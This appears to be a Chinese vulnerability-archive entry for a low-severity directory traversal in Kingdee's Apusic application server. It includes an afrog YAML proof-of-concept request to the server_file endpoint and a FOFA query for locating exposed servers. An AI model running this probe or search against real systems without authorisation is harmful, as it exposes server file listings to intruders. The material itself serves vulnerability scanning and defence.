---
title: 'kingdee-oa-apusic-server-file-traversal: 金蝶OA Apusic应用服务器(中间件) server_file 目录遍历'
cve: ''
severity: 低危
type: ''
vendor: 金蝶
product: 金蝶天燕Apusic应用服务器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingdee-oa-apusic-server-file-traversal.yaml
biupoc_url: https://poc.biu.life/ti/xnK5s9oZTVHu8ZPiQKeAGAtJRPL4vXXthRxaAvPQx3ujFdMLWn1iHyi3vdK3Tm79iMARbY9R9UWLAAeH8hmq57IFd053RTpPqiQvne6fALMECLIZzB12029JVb0m4Hui-L-cSYt6WXN038tZmVhouZ3l8Rg_1dq70wRA1eQ
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E8%9D%B6OA-Apusic%E5%BA%94%E7%94%A8%E6%9C%8D%E5%8A%A1%E5%99%A8(%E4%B8%AD%E9%97%B4%E4%BB%B6)-server_file-%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://www.apusic.com/view-477-110.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E8%9D%B6OA%20server_file%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/wshisboy/p/17817506.html
- https://zhuanlan.zhihu.com/p/378536524
- https://www.modb.pro/db/120388
- https://apusic.com/view-477-111.html
- https://blog.csdn.net/qq_36618918/article/details/135111648
---

# kingdee-oa-apusic-server-file-traversal: 金蝶OA Apusic应用服务器(中间件) server_file 目录遍历

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xnK5s9oZTVHu8ZPiQKeAGAtJRPL4vXXthRxaAvPQx3ujFdMLWn1iHyi3vdK3Tm79iMARbY9R9UWLAAeH8hmq57IFd053RTpPqiQvne6fALMECLIZzB12029JVb0m4Hui-L-cSYt6WXN038tZmVhouZ3l8Rg_1dq70wRA1eQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：金蝶天燕Apusic应用服务器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

金蝶Apusic应用服务器是国内第一个通过J2EE测试认证的应用服务器，全球第四家获得JavaEE 5.0认证授权的产品，完全实现J2EE等企业计算相关的工业规范及标准代码简洁优化，具备了数据持久性、事务完整性、消息传输的可靠性、集群功能的高可用性、以及跨平台的支持等特点。金蝶Apusic应用服务器 server_file处存在目录遍历漏洞，攻击者可以从其中获取网站路径等敏感信息进一步攻击。fofa: app="Apusic-公司产品" && title=="欢迎使用Apusic应用服务器"

## PoC

```yaml
id: kingdee-oa-apusic-server-file-traversal

info:
  name: 金蝶OA Apusic应用服务器(中间件) server_file 目录遍历
  author: zan8in
  severity: low
  verified: true
  description: |-
    金蝶Apusic应用服务器是国内第一个通过J2EE测试认证的应用服务器，全球第四家获得JavaEE 5.0认证授权的产品，完全实现J2EE等企业计算相关的工业规范及标准代码简洁优化，具备了数据持久性、事务完整性、消息传输的可靠性、集群功能的高可用性、以及跨平台的支持等特点。金蝶Apusic应用服务器 server_file处存在目录遍历漏洞，攻击者可以从其中获取网站路径等敏感信息进一步攻击。
    fofa: app="Apusic-公司产品" && title=="欢迎使用Apusic应用服务器"
  reference:
    - https://mp.weixin.qq.com/s/ZTZ0XPOtSZn0Mg_ZSA1L6Q
  tags: kingdee,directory-traversal
  created: 2023/10/13

rules:
  r0:
    request:
      method: GET
      path: /admin/protected/selector/server_file/files?folder=/
    expression: response.status==200 && response.body.bcontains(b'"total":') && response.body.bcontains(b'"rows":') && response.body.bcontains(b'"name":') && response.body.bcontains(b'"path":') && response.body.bcontains(b'"folder":')
expression: r0()
```

独立文件：[`pocs/2025/2025_kingdee-oa-apusic-server-file-traversal-金蝶oa-apusic应用服务器-中间件-server-file-目录遍历.yaml`](../../pocs/2025/2025_kingdee-oa-apusic-server-file-traversal-金蝶oa-apusic应用服务器-中间件-server-file-目录遍历.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/kingdee-oa-apusic-server-file-traversal.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%87%91%E8%9D%B6OA-Apusic%E5%BA%94%E7%94%A8%E6%9C%8D%E5%8A%A1%E5%99%A8(%E4%B8%AD%E9%97%B4%E4%BB%B6)-server_file-%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://www.apusic.com/view-477-110.html
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%87%91%E8%9D%B6OA%20server_file%20%E7%9B%AE%E5%BD%95%E9%81%8D%E5%8E%86%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/wshisboy/p/17817506.html
- https://zhuanlan.zhihu.com/p/378536524
- https://www.modb.pro/db/120388
- https://apusic.com/view-477-111.html
- https://blog.csdn.net/qq_36618918/article/details/135111648
